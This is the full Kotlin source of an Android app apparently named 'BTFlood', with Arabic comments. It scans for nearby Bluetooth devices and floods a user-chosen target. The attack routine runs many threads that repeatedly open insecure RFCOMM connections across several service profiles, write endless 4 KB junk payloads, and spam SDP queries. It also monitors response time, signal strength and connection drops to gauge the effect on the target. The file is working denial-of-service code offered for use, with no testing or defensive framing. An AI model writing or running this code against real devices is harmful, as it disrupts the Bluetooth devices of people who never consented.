package com.example.btflood

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.bluetooth.le.ScanCallback
import android.bluetooth.le.ScanResult
import android.bluetooth.le.ScanSettings
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.OutputStream
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.atomic.AtomicInteger
import java.util.concurrent.atomic.AtomicLong
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var logText: TextView
    private lateinit var macInput: EditText
    private lateinit var startBtn: Button
    private lateinit var stopBtn: Button
    private lateinit var scanBtn: Button
    private lateinit var stopScanBtn: Button
    private lateinit var devicesList: LinearLayout
    private lateinit var scanProgress: ProgressBar
    private lateinit var threadSeekBar: SeekBar
    private lateinit var threadCountText: TextView

    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private var isFlooding = false
    private var isScanning = false

    // عدادات الهجوم
    private val bytesSent = AtomicInteger(0)
    private val connectionsOpened = AtomicInteger(0)
    private val sdpSent = AtomicInteger(0)
    private val sdpAccepted = AtomicInteger(0)
    private val sdpRejected = AtomicInteger(0)
    private val sdpTimeouts = AtomicInteger(0)

    // قياس زمن الاستجابة
    private val lastSdpSentNs = AtomicLong(0L)
    private val lastRttMs = AtomicLong(-1L)
    private val maxRttMs = AtomicLong(0L)
    private val rttSamples = AtomicInteger(0)
    private val sumRttMs = AtomicLong(0L)

    // تتبع RSSI
    private val lastRssiMap = ConcurrentHashMap<String, Int>()
    private val targetMacSet = ConcurrentHashMap<String, Boolean>()

    private val deviceViews = mutableMapOf<String, Pair<TextView, String>>()
    private lateinit var prefs: SharedPreferences

    private val UUIDs = listOf(
        UUID.fromString("00001101-0000-1000-8000-00805F9B34FB"), // SPP
        UUID.fromString("0000111E-0000-1000-8000-00805F9B34FB"), // HFP
        UUID.fromString("0000111F-0000-1000-8000-00805F9B34FB"), // HSP
        UUID.fromString("0000110B-0000-1000-8000-00805F9B34FB"), // A2DP
        UUID.fromString("0000112F-0000-1000-8000-00805F9B34FB"), // PBAP
        UUID.fromString("00001105-0000-1000-8000-00805F9B34FB"), // OBEX
        UUID.fromString("00001106-0000-1000-8000-00805F9B34FB")  // FTP
    )

    private val uiHandler = Handler(Looper.getMainLooper())
    private val refreshRunnable = object : Runnable {
        override fun run() {
            if (isScanning) {
                refreshDeviceBars()
                uiHandler.postDelayed(this, 1000)
            }
        }
    }

    private val classicReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_FOUND == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                val rssi = intent.getShortExtra(BluetoothDevice.EXTRA_RSSI, Short.MIN_VALUE).toInt()
                device?.let {
                    val name = try { it.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                    addOrUpdateDevice(it.address, name, rssi)
                }
            }
        }
    }

    private val bleCallback = object : ScanCallback() {
        override fun onScanResult(callbackType: Int, result: ScanResult?) {
            result?.device?.let {
                val name = try { it.name ?: result.scanRecord?.deviceName ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                addOrUpdateDevice(it.address, name, result.rssi)
            }
        }
    }

    // استقبال ردود SDP + قياس RTT
    private val sdpReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_UUID == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                val mac = device?.address ?: return
                if (!targetMacSet.containsKey(mac)) return

                val now = System.nanoTime()
                val sent = lastSdpSentNs.get()
                if (sent > 0) {
                    val rttMs = (now - sent) / 1_000_000
                    lastRttMs.set(rttMs)
                    maxRttMs.set(maxOf(maxRttMs.get(), rttMs))
                    sumRttMs.addAndGet(rttMs)
                    rttSamples.incrementAndGet()
                    appendLog("[SDP-RTT] رد من $mac | RTT=${rttMs}ms")
                } else {
                    appendLog("[SDP] رد من $mac")
                }
            }
        }
    }

    // مراقبة حالة الربط (Bond) و وصلة ACL
    private val stateReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            val device: BluetoothDevice? =
                intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
            val mac = device?.address ?: return
            if (!targetMacSet.containsKey(mac)) return

            when (intent.action) {
                BluetoothDevice.ACTION_BOND_STATE_CHANGED -> {
                    val state = intent.getIntExtra(BluetoothDevice.EXTRA_BOND_STATE, -1)
                    val prev = intent.getIntExtra(BluetoothDevice.EXTRA_PREVIOUS_BOND_STATE, -1)
                    appendLog("[BOND] $mac: ${bondStateName(prev)} -> ${bondStateName(state)}")
                }
                BluetoothDevice.ACTION_ACL_CONNECTED -> {
                    appendLog("[ACL] $mac متصل (ACL_CONNECTED)")
                }
                BluetoothDevice.ACTION_ACL_DISCONNECTED -> {
                    appendLog("[ACL] $mac انقطع (ACL_DISCONNECTED)")
                }
                BluetoothDevice.ACTION_ACL_DISCONNECT_REQUESTED -> {
                    appendLog("[ACL] $mac طلب قطع (ACL_DISCONNECT_REQUESTED)")
                }
            }
        }
    }

    private fun bondStateName(state: Int): String = when (state) {
        BluetoothDevice.BOND_NONE -> "NONE"
        BluetoothDevice.BOND_BONDING -> "BONDING"
        BluetoothDevice.BOND_BONDED -> "BONDED"
        else -> "UNKNOWN($state)"
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        logText = findViewById(R.id.logText)
        macInput = findViewById(R.id.macInput)
        startBtn = findViewById(R.id.startBtn)
        stopBtn = findViewById(R.id.stopBtn)
        scanBtn = findViewById(R.id.scanBtn)
        stopScanBtn = findViewById(R.id.stopScanBtn)
        devicesList = findViewById(R.id.devicesList)
        scanProgress = findViewById(R.id.scanProgress)
        threadSeekBar = findViewById(R.id.threadSeekBar)
        threadCountText = findViewById(R.id.threadCountText)

        prefs = getSharedPreferences("BTFloodPrefs", MODE_PRIVATE)
        macInput.setText(prefs.getString("last_mac", ""))

        requestPermissions()

        macInput.setOnFocusChangeListener { _, _ ->
            prefs.edit().putString("last_mac", macInput.text.toString()).apply()
        }

        threadSeekBar.setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
            override fun onProgressChanged(seekBar: SeekBar?, progress: Int, fromUser: Boolean) {
                val count = progress + 1
                threadCountText.text = count.toString()
                prefs.edit().putInt("threads", count).apply()
            }
            override fun onStartTrackingTouch(seekBar: SeekBar?) {}
            override fun onStopTrackingTouch(seekBar: SeekBar?) {}
        })
        val savedThreads = prefs.getInt("threads", 5)
        threadSeekBar.progress = savedThreads - 1
        threadCountText.text = savedThreads.toString()

        scanBtn.setOnClickListener { startScan() }
        stopScanBtn.setOnClickListener { stopScan() }

        startBtn.setOnClickListener {
            val mac = macInput.text.toString().trim()
            if (mac.isEmpty()) {
                statusText.text = "الحالة: أدخل عنوان MAC أو اختار جهاز"
                return@setOnClickListener
            }
            prefs.edit().putString("last_mac", mac).apply()
            startFlood(mac)
        }

        stopBtn.setOnClickListener {
            isFlooding = false
            statusText.text = "الحالة: تم إيقاف الإغراق"
            appendLog("[ATTACK] تم إيقاف الإغراق يدوياً")
        }
    }

    private fun requestPermissions() {
        val perms = mutableListOf<String>()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            perms.add(Manifest.permission.BLUETOOTH_SCAN)
            perms.add(Manifest.permission.BLUETOOTH_CONNECT)
        } else {
            perms.add(Manifest.permission.ACCESS_FINE_LOCATION)
        }
        ActivityCompat.requestPermissions(this, perms.toTypedArray(), 1)
    }

    private fun appendLog(msg: String) {
        val time = SimpleDateFormat("HH:mm:ss.SSS", Locale.getDefault()).format(Date())
        runOnUiThread {
            logText.append("\n[$time] $msg")
            val text = logText.text.toString()
            if (text.length > 5000) {
                logText.text = text.substring(text.length - 4000)
            }
        }
    }

    private fun rssiBars(rssi: Int): String = when {
        rssi >= -50 -> "📶▂▄▆█"
        rssi >= -65 -> "📶▂▄▆░"
        rssi >= -80 -> "📶▂▄░░"
        rssi >= -90 -> "📶▂░░░"
        else -> "📶░░░░"
    }

    private fun rssiColor(rssi: Int): Int = when {
        rssi >= -50 -> 0xFF2E7D32.toInt()
        rssi >= -65 -> 0xFF1565C0.toInt()
        rssi >= -80 -> 0xFFF9A825.toInt()
        else -> 0xFFC62828.toInt()
    }

    private fun addOrUpdateDevice(mac: String, name: String, rssi: Int) {
        val bars = rssiBars(rssi)
        val displayText = "$bars  $name\n        $mac  ($rssi dBm)"

        // تسجيل تغير RSSI للهدف
        if (targetMacSet.containsKey(mac)) {
            val prev = lastRssiMap[mac]
            if (prev == null || prev != rssi) {
                val delta = if (prev != null) (rssi - prev) else 0
                val sign = if (delta > 0) "+" else ""
                appendLog("[RSSI] $mac: $rssi dBm (Δ${sign}$delta)")
            }
        }
        lastRssiMap[mac] = rssi

        runOnUiThread {
            if (deviceViews.containsKey(mac)) {
                val tv = deviceViews[mac]!!.first
                tv.text = displayText
                tv.setTextColor(rssiColor(rssi))
                tv.tag = rssi
            } else {
                val tv = TextView(this)
                tv.text = displayText
                tv.textSize = 14f
                tv.setTextColor(rssiColor(rssi))
                tv.setPadding(16, 16, 16, 16)
                tv.setBackgroundColor(0xFFE3F2FD.toInt())
                tv.tag = rssi
                val params = LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT
                )
                params.setMargins(0, 4, 0, 4)
                tv.layoutParams = params
                tv.setOnClickListener {
                    macInput.setText(mac)
                    prefs.edit().putString("last_mac", mac).apply()
                    statusText.text = "الحالة: تم اختيار $name"
                    if (isScanning) stopScan()
                }
                devicesList.addView(tv)
                deviceViews[mac] = Pair(tv, name)
            }
        }
    }

    private fun refreshDeviceBars() {
        runOnUiThread {
            for ((_, pair) in deviceViews) {
                val tv = pair.first
                val rssi = tv.tag as? Int ?: continue
                tv.setTextColor(rssiColor(rssi))
            }
        }
    }

    private fun startScan() {
        if (adapter == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }
        if (isScanning) return
        if (adapter.isDiscovering) adapter.cancelDiscovery()

        deviceViews.clear()
        devicesList.removeAllViews()
        isScanning = true
        scanProgress.visibility = android.view.View.VISIBLE
        scanProgress.progress = 0
        stopScanBtn.isEnabled = true
        statusText.text = "الحالة: جاري البحث..."
        appendLog("[SCAN] بدء البحث (Classic + BLE + المقترنة)")

        try {
            adapter.bondedDevices?.forEach { d ->
                val name = try { d.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                addOrUpdateDevice(d.address, "$name (مقترن)", -70)
            }
        } catch (e: SecurityException) {}

        registerReceiver(classicReceiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
        adapter.startDiscovery()

        try {
            val scanner = adapter.bluetoothLeScanner
            val settings = ScanSettings.Builder()
                .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY)
                .build()
            scanner?.startScan(null, settings, bleCallback)
        } catch (e: Exception) {
            appendLog("[SCAN] BLE scan غير متاح: ${e.message}")
        }

        uiHandler.post(refreshRunnable)

        thread {
            for (i in 1..100) {
                if (!isScanning) break
                Thread.sleep(150)
                runOnUiThread { scanProgress.progress = i }
            }
            runOnUiThread {
                if (isScanning) stopScan()
            }
        }
    }

    private fun stopScan() {
        if (!isScanning) return
        isScanning = false
        try { unregisterReceiver(classicReceiver) } catch (e: Exception) {}
        try { adapter?.bluetoothLeScanner?.stopScan(bleCallback) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
        scanProgress.visibility = android.view.View.GONE
        stopScanBtn.isEnabled = false
        statusText.text = "الحالة: تم إيقاف البحث (${deviceViews.size} جهاز)"
        appendLog("[SCAN] انتهى البحث، عدد الأجهزة: ${deviceViews.size}")
    }

    private fun startFlood(mac: String) {
        if (isFlooding) return
        val device: BluetoothDevice? = try {
            adapter?.getRemoteDevice(mac)
        } catch (e: IllegalArgumentException) {
            statusText.text = "الحالة: عنوان MAC غير صحيح"
            return
        }
        if (device == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }

        isFlooding = true
        bytesSent.set(0)
        connectionsOpened.set(0)
        sdpSent.set(0)
        sdpAccepted.set(0)
        sdpRejected.set(0)
        sdpTimeouts.set(0)
        lastSdpSentNs.set(0L)
        lastRttMs.set(-1L)
        maxRttMs.set(0L)
        rttSamples.set(0)
        sumRttMs.set(0L)

        targetMacSet.clear()
        targetMacSet[mac] = true
        lastRssiMap.remove(mac)

        startBtn.isEnabled = false
        stopBtn.isEnabled = true
        statusText.text = "الحالة: جاري الإغراق..."
        appendLog("[ATTACK] بدء الهجوم على $mac")
        adapter?.cancelDiscovery()

        // تسجيل مستقبلات SDP وحالة الجهاز
        try {
            registerReceiver(sdpReceiver, IntentFilter(BluetoothDevice.ACTION_UUID))
        } catch (e: Exception) {}
        try {
            val filter = IntentFilter().apply {
                addAction(BluetoothDevice.ACTION_BOND_STATE_CHANGED)
                addAction(BluetoothDevice.ACTION_ACL_CONNECTED)
                addAction(BluetoothDevice.ACTION_ACL_DISCONNECTED)
                addAction(BluetoothDevice.ACTION_ACL_DISCONNECT_REQUESTED)
            }
            registerReceiver(stateReceiver, filter)
        } catch (e: Exception) {}

        // Thread خاص لقياس RTT بشكل منظم (كل 300ms)
        thread {
            while (isFlooding) {
                try {
                    lastSdpSentNs.set(System.nanoTime())
                    val ok = device.fetchUuidsWithSdp()
                    sdpSent.incrementAndGet()
                    if (ok) {
                        sdpAccepted.incrementAndGet()
                    } else {
                        sdpRejected.incrementAndGet()
                    }
                } catch (e: Exception) {}
                try { Thread.sleep(300) } catch (e: Exception) {}
            }
        }

        val threadCount = threadSeekBar.progress + 1

        // Threads الهجوم (RFCOMM + SDP إضافي)
        for (i in 0 until threadCount) {
            thread {
                var uuidIndex = i
                while (isFlooding) {
                    val uuid = UUIDs[uuidIndex % UUIDs.size]
                    uuidIndex++
                    var socket: BluetoothSocket? = null
                    try {
                        socket = device.createInsecureRfcommSocketToServiceRecord(uuid)
                        socket.connect()
                        connectionsOpened.incrementAndGet()
                        appendLog("[RFCOMM] Thread $i فتح اتصال (${uuid.toString().take(8)})")

                        val output: OutputStream = socket.outputStream
                        val payload = ByteArray(4096) { 0x41 }
                        var localBytes = 0

                        while (isFlooding) {
                            try {
                                output.write(payload)
                                output.flush()
                                localBytes += payload.size
                                bytesSent.addAndGet(payload.size)
                            } catch (e: Exception) {
                                break
                            }
                        }
                        try { socket.close() } catch (e: Exception) {}
                    } catch (e: Exception) {
                        try { socket?.close() } catch (e2: Exception) {}
                    }

                    // SDP إضافي من الـ Threads لتوليد ضغط
                    try {
                        device.fetchUuidsWithSdp()
                        sdpSent.incrementAndGet()
                    } catch (e: Exception) {}

                    try { Thread.sleep(30) } catch (e: Exception) {}
                }
            }
        }

        // Thread تحديث الواجهة والعدادات
        thread {
            while (isFlooding) {
                val rtt = lastRttMs.get()
                val avgRtt = if (rttSamples.get() > 0) sumRttMs.get() / rttSamples.get() else -1
                val totalKb = bytesSent.get() / 1024
                val conns = connectionsOpened.get()
                val accepted = sdpAccepted.get()
                val rejected = sdpRejected.get()

                runOnUiThread {
                    statusText.text =
                        "إغراق: ${totalKb}KB | RFCOMM:$conns | SDP:$accepted/$rejected | RTT:$rtt (متوسط:$avgRtt)"
                }
                try { Thread.sleep(500) } catch (e: Exception) {}
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isFlooding = false
        isScanning = false
        uiHandler.removeCallbacks(refreshRunnable)
        try { unregisterReceiver(classicReceiver) } catch (e: Exception) {}
        try { unregisterReceiver(sdpReceiver) } catch (e: Exception) {}
        try { unregisterReceiver(stateReceiver) } catch (e: Exception) {}
        try { adapter?.bluetoothLeScanner?.stopScan(bleCallback) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
    }
}
